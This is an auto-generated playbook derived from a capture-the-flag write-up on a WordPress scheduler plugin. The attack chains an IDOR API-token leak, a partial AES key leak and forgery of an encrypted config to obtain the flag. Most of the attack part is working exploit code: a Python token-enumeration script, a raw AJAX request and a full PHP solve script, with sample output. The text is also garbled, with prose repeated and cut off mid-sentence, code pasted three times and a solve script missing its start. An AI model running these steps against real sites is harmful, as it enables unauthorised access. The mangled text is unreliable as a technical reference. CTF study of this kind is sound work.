# Patchstack Scheduler Pro

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BFC00DE01A7453A2`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-Alliance-CTF-S02E01/Patchstack-Scheduler-Pro/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Patchstack-Scheduler-Pro/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Patchstack Alliance CTF S 02 E 01
**Difficulty:** 

## Description

18 solves / 350 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

18 solves / 350 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Patchstack Scheduler Pro and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Leaking AES key
- Leaking AES key (command 2)
- Leaking AES key (command 3)

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: Just like my writeup for the A Nice Block challenge, we should first take a look at the server-given/docker/wordpress/toolbox/Makefile file: As you can see, it uses the WP CLI to set up the WordPress site, including activate plugin patchstack-scheduler-pro and create 50 random posts. Huh, why it's creating 50 posts? Although they are all draft posts, 1 of them stood out the most: In here, one of many random posts will have title "Patchstack Scheduler Co

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Patchstack-Scheduler-Pro)-[2025.02.24|19:02:48(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Patchstack-Scheduler-Pro)-[2025.02.24|19:02:50(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh  
  inflating: server-given/Makefile   
   creating: server-given/challenge-custom/
   creating: server-given/challenge-custom/patchstack-scheduler-pro/
  inflating: server-given/challenge-custom/patchstack-scheduler-pro/patchstack-scheduler-pro.php  
   creating: server-given/challenge-custom/patchstack-scheduler-pro/includes/
  [...]
  inflating: server-given/docker/wordpress/toolbox/Dockerfile  
  inflating: server-given/Dockerfile  
  inflating: server-given/.env       
  inflating: server-given/docker-compose.yml
...
[...]
# Activate plugin first to generate API token
$(WP_CLI) plugin activate patchstack-scheduler-pro
@sleep 5  # Give it a moment to generate the token

# Generate a random position between 1 and 50 for the config post
@RANDOM_POS

### analysis: Leaking AES key

In private method get_encrypted_config, a default config is encrypted with the key's partial UUIDv4: As you can see, the key it used in here is just the first 16 characters of the UUIDv4 string. After that, it'll return the base64 encoded partial UUIDv4 string and the base64 decoded encrypted bytes. Since UUIDv4 has 36 characters (32 hex digits + 4 dashes), this method effectively leaks almost the first half of the key. Great! How can we call this private method then? If we look at AJAX action p

```python
#!/usr/bin/env python3
import requests

AJAX_ENDPOINT = '/wp-admin/admin-ajax.php'
READ_POST_AJAX_ACTION = 'patchstack_scheduler_preview'

def getApiToken(baseUrl):
    for postId in range(1, 100):
        print(f'[*] Trying post ID: {postId}', end='\r')
        parameter = {
            'action': READ_POST_AJAX_ACTION,
            'post_id': str(postId)
        }
        jsonResponse = requests.get(f'{baseUrl}{AJAX_ENDPOINT}', params=parameter).json()
        if jsonResponse['data'] == 'Post not found':
            continue
        if not jsonResponse['data']['content'].startswith('API Token: '):
            continue

        return jsonResponse['data']['content'].split(': ')[1]

if __name__ == '__main__':
    baseUrl = 'http://{target_ip}:9192'
    apiToken = getApiToken(baseUrl)
    print(f'\n[+] API token: <REDACTED_SECRET>')
```

**Expected:** class PatchstackSchedulerPro {
    [...]
    private function get_encrypted_config() {
        $config = array(
            'status' => 'draft',
            'permissions' => array(
                'view' => true,
                'edit' => false
            ),
            'encryption_key' => $this->encryption_key
        );
        
        $uuid = substr($this->encryption_key, 0, 16);
        $encrypted = openssl_encrypt(
            json_encode($config),
            'AES-256-CBC',
            $uuid,
            0,
            $uuid
        );
        
        return base64_encode($uuid . base64_decode($encrypted));
    }
}
...
class PatchstackSchedulerPro {
    [...]
    private function __construct() {
        [...]
        add_action('wp_ajax_nopriv_patchstack_scheduler_compare', array($this, 'handle_compare_request'));
        add_action('wp_ajax_patchstack_scheduler_compare', array($this, 'handle_compare_request'));
        [...]
    }
    [...]
    public function handle_compare_request() {
        [...]
        if (isset($data['revision_data']) && isset($data['revision_data']['post_status'])) {
            $status = $data['revision_data']['post_status'];
            if ($sta

### analysis: Leaking AES key (command 2)

In private method get_encrypted_config, a default config is encrypted with the key's partial UUIDv4: As you can see, the key it used in here is just the first 16 characters of the UUIDv4 string. After that, it'll return the base64 encoded partial UUIDv4 string and the base64 decoded encrypted bytes. Since UUIDv4 has 36 characters (32 hex digits + 4 dashes), this method effectively leaks almost the first half of the key. Great! How can we call this private method then? If we look at AJAX action p

Documented artifact:
POST /wp-admin/admin-ajax.php?action=patchstack_scheduler_compare HTTP/1.1
Host: {target_ip}:9192
Content-Length: 150
Content-Type: application/json;charset=UTF-8

{
    "api_token": "X1xyWiJlgs0uCvEyRwGfNLrTlpFas3mS",
    "encryption_key": true,
    "revision_data": {
        "post_status": "draft"
    }
}

**Expected:** class PatchstackSchedulerPro {
    [...]
    private function get_encrypted_config() {
        $config = array(
            'status' => 'draft',
            'permissions' => array(
                'view' => true,
                'edit' => false
            ),
            'encryption_key' => $this->encryption_key
        );
        
        $uuid = substr($this->encryption_key, 0, 16);
        $encrypted = openssl_encrypt(
            json_encode($config),
            'AES-256-CBC',
            $uuid,
            0,
            $uuid
        );
        
        return base64_encode($uuid . base64_decode($encrypted));
    }
}
...
class PatchstackSchedulerPro {
    [...]
    private function __construct() {
        [...]
        add_action('wp_ajax_nopriv_patchstack_scheduler_compare', array($this, 'handle_compare_request'));
        add_action('wp_ajax_patchstack_scheduler_compare', array($this, 'handle_compare_request'));
        [...]
    }
    [...]
    public function handle_compare_request() {
        [...]
        if (isset($data['revision_data']) && isset($data['revision_data']['post_status'])) {
            $status = $data['revision_data']['post_status'];
            if ($sta

### analysis: Leaking AES key (command 3)

In private method get_encrypted_config, a default config is encrypted with the key's partial UUIDv4: As you can see, the key it used in here is just the first 16 characters of the UUIDv4 string. After that, it'll return the base64 encoded partial UUIDv4 string and the base64 decoded encrypted bytes. Since UUIDv4 has 36 characters (32 hex digits + 4 dashes), this method effectively leaks almost the first half of the key. Great! How can we call this private method then? If we look at AJAX action p

Documented artifact:
{
    "success": true,
    "data": {
        "encrypted_config": "MWEwNDY1YWQtMTFkMy00NG3dDSyMtvZuU+aUR3m+mhbmL97Xms5PKdE68WEwW3Qm54qJ9mGDY4Ar39kDk23WXzu5T7MZ/RKX2bdbRO7jcbp1ALhvPEpVM2LAM0a6y+cnM7bok0/lA2APiaurEdz4eH6xddsf6RQ/AeO9QNCZI/1iQC1rpGJyA40KmhIwl6Vg"
    }
}

**Expected:** class PatchstackSchedulerPro {
    [...]
    private function get_encrypted_config() {
        $config = array(
            'status' => 'draft',
            'permissions' => array(
                'view' => true,
                'edit' => false
            ),
            'encryption_key' => $this->encryption_key
        );
        
        $uuid = substr($this->encryption_key, 0, 16);
        $encrypted = openssl_encrypt(
            json_encode($config),
            'AES-256-CBC',
            $uuid,
            0,
            $uuid
        );
        
        return base64_encode($uuid . base64_decode($encrypted));
    }
}
...
class PatchstackSchedulerPro {
    [...]
    private function __construct() {
        [...]
        add_action('wp_ajax_nopriv_patchstack_scheduler_compare', array($this, 'handle_compare_request'));
        add_action('wp_ajax_patchstack_scheduler_compare', array($this, 'handle_compare_request'));
        [...]
    }
    [...]
    public function handle_compare_request() {
        [...]
        if (isset($data['revision_data']) && isset($data['revision_data']['post_status'])) {
            $status = $data['revision_data']['post_status'];
            if ($sta

### analysis: Forging Our Own Encrypted Data

With the fully leaked encryption key, we can now forge our own encrypted data! One thing to notice is that the plugin uses a different key to encrypt and decrypt: So, to forge our own encrypted data, we need to use the fully leaked 36 characters key instead of the partial leaked one:

```php
// decryption
openssl_decrypt(
    base64_encode($encrypted),
    'AES-256-CBC',
    $this->encryption_key, // 36 characters of the encryption key
    0,
    $uuid
);

// encryption
openssl_encrypt(
    json_encode($config),
    'AES-256-CBC',
    $uuid, // 16 characters of the encryption key
    0,
    $uuid
);
```

**Expected:** function forgeConfig($decryptedConfig) {
    $decryptedConfig['status'] = 'publish';
    $decryptedConfig['permissions'] = array( 'all' => true );
    $decryptedConfig['flag_access'] = true;

    $uuid = substr($decryptedConfig['encryption_key'], 0, 16);
    $encryptedForgedConfig = openssl_encrypt(
        json_encode($decryptedConfig),
        'AES-256-CBC',
        $decryptedConfig['encryption_key'],
        0,
        $uuid
    );
    return base64_encode($uuid . base64_decode($encryptedForgedConfig));
}
[...]
$encryptedForgedConfig = forgeConfig($decryptedConfig);
echo "[*] Forged encrypted config:\n";
print_r($encryptedForgedConfig);
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Patchstack-Scheduler-Pro)-[2025.02.24|21:18:03(HKT)]
└> php forge_encrypted_data.php
[...]
[*] Forged encrypted config:
MWEwNDY1YWQtMTFkMy00NBNIFjAu66sd6Nnz83BhD+1Jpn18yM/ym6Szov5d8MU2XUbu+dvlmap+PuHPfiDhXyqtUuJL55byn0tM+OX+M43UVWSi3c06YVe3g5qVVs5ajv+LPOWaddqVJHtyvbLDwU9JApfPhg++Y+F/G/UpjSSRtBnt0cwv2G1jg5Xv2Xg2

### exploitation: Exploitation

To get the flag, we need to: 1. Get the API token via AJAX action that is vulnerable to IDOR 2. Leak the encryption key via bypassing the validations 3. Forge our own encrypted config 4. Get the flag via AJAX action patchstack_scheduler_settings with the forged config To automate the above steps, I've written the following solve PHP script: solve.php Flag: <REDACTED_FLAG>

```php
baseUrl = $baseUrl;
    }

    public function getApiToken() {
        for ($postId=1; $postId baseUrl . $this->AJAX_ENDPOINT . '?action=' . $this->READ_POST_AJAX_ACTION . '&post_id=' . strval($postId));
            curl_setopt($handle, CURLOPT_RETURNTRANSFER, true);
            $response = curl_exec($handle);
            curl_close($handle);

            $jsonResponse = json_decode($response, true);
            if ($jsonResponse['data'] === 'Post not found') {
                continue;
            }
            if (!str_starts_with($jsonResponse['data']['content'], 'API Token: ')) {
                continue;
            }
    
            return explode(': ', $jsonResponse['data']['content'])[1];
        }
    }

    public function getEncryptedConfig($apiToken) {
        $jsonData = json_encode(array(
            'api_token' => $apiToken,
            'encryption_key' => true,
            'revision_data' => array( 'post_status' => 'draft' )
        ));

        $handle = curl_init($this->baseUrl . $this->AJAX_ENDPOINT . '?action=' . $this->GET_ENCRYPTED_CONFIG_AJAX_ACTION);
        curl_setopt($handle, CURLOPT_HTTPHEADER, array('Content-Type: application/json'));
        curl_setopt($handle, CURLOPT_POST, 1);
        curl_setopt($handle, CURLOPT_POSTFIELDS, $jsonData);
        curl_setopt($handle, CURLOPT_RETURNTRANSFER, true);
        $response = curl_exec($handle);
        curl_close($handle);

        return json_decode($response, true)['data']['encrypted_config'];
    }

    public function getFullEncryptionKey($encryptedDataWithUUid) {
        $decoded = base64_decode($encryptedDataWithUUid);
        $partiallyLeakedUuidv4 = substr($decoded, 0, 16);
        $encryptedData = substr($decoded, 16);
        $decryptedData = openssl_decrypt(
            base64_encode($encryptedData),
            'AES-256-CBC',
            $partiallyLeakedUuidv4,
            0,
            $partiallyLeakedUuidv4
        );
        
        return json_decode($decryptedData, true);
    }
    
    public function forgeConfig($decryptedConfig) {
        $decryptedConfig['status'] = 'publish';
        $decryptedConfig['permissions'] = array( 'all' => true );
        $decryptedConfig['flag_access'] = true;
    
        $uuid = substr($decryptedConfig['encryption_key'], 0, 16);
        $encryptedForgedConfig = openssl_encrypt(
            json_encode($decryptedConfig),
            'AES-256-CBC',
            $decryptedConfig['encryption_key'],
            0,
            $uuid
        );
        return base64_encode($uuid . base64_decode($encryptedForgedConfig));
    }

    public function getFlag($encryptedForgedConfig) {
        $jsonData = json_encode(array( 'config' => $encryptedForgedConfig ));

        $handle = curl_init($this->baseUrl . $this->AJAX_ENDPOINT . '?action=' . $this->GET_FLAG_AJAX_ACTION);
        curl_setopt($handle, CURLOPT_HTTPHEADER, array('Content-Type: application/json'));
        curl_setopt($handle, CURLOPT_POST, 1);
        curl_setopt($handle, CURLOPT_POSTFIELDS, $jsonData);
        curl_setopt($handle, CURLOPT_RETURNTRANSFER, true);
        $response = curl_exec($handle);
        curl_close($handle);

        $flag = json_decode($response, true)['data']['flag'];
        printf(PHP_EOL . '[+] Flag: %s', $flag);
    }

    public function solve() {
        echo "[*] Getting the API token...\n";
        $apiToken = $this->getApiToken();
        printf('[+] API token: %s' . PHP_EOL, $apiToken);

        $encryptedDataWithUUid = $this->getEncryptedConfig($apiToken);
        echo "[*] Encrypted config:\n";
        print_r($encryptedDataWithUUid);

        $decryptedConfig = $this->getFullEncryptionKey($encryptedDataWithUUid);
        echo "\n[*] Decrypted config:\n";
        print_r($decryptedConfig);
        
        $encryptedForgedConfig = $this->forgeConfig($decryptedConfig);
        echo "[*] Forged encrypted config:\n";
        print_r($encryptedForgedConfig);

        $this->getFlag($encryptedForgedConfig);
    }
}

$baseUrl = 'http://{target_ip}:9192';
$solver = new Solver($baseUrl);

$solver->solve();
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Patchstack-Scheduler-Pro)-[2025.02.24|21:48:43(HKT)]
└> php solve.php
[*] Getting the API token...
[+] API token: <REDACTED_SECRET>
[*] Encrypted config:
MWEwNDY1YWQtMTFkMy00NG3dDSyMtvZuU+aUR3m+mhbmL97Xms5PKdE68WEwW3Qm54qJ9mGDY4Ar39kDk23WXzu5T7MZ/RKX2bdbRO7jcbp1ALhvPEpVM2LAM0a6y+cnM7bok0/lA2APiaurEdz4eH6xddsf6RQ/AeO9QNCZI/1iQC1rpGJyA40KmhIwl6Vg
[*] Decrypted config:
Array
(
    [status] => draft
    [permissions] => Array
        (
            [view] => 1
            [edit] => 
        )

    [encryption_key] => 1a0465ad-11d3-440c-9b80-42d429652c9c
)
[*] Forged encrypted config:
MWEwNDY1YWQtMTFkMy00NBNIFjAu66sd6Nnz83BhD+1Jpn18yM/ym6Szov5d8MU2XUbu+dvlmap+PuHPfiDhXyqtUuJL55byn0tM+OX+M43UVWSi3c06YVe3g5qVVs5ajv+LPOWaddqVJHtyvbLDwU9JApfPhg++Y+F/G/UpjSSRtBnt0cwv2G1jg5Xv2Xg2
[+] Flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-Alliance-CTF-S02E01/Patchstack-Scheduler-Pro/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Patchstack-Scheduler-Pro/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
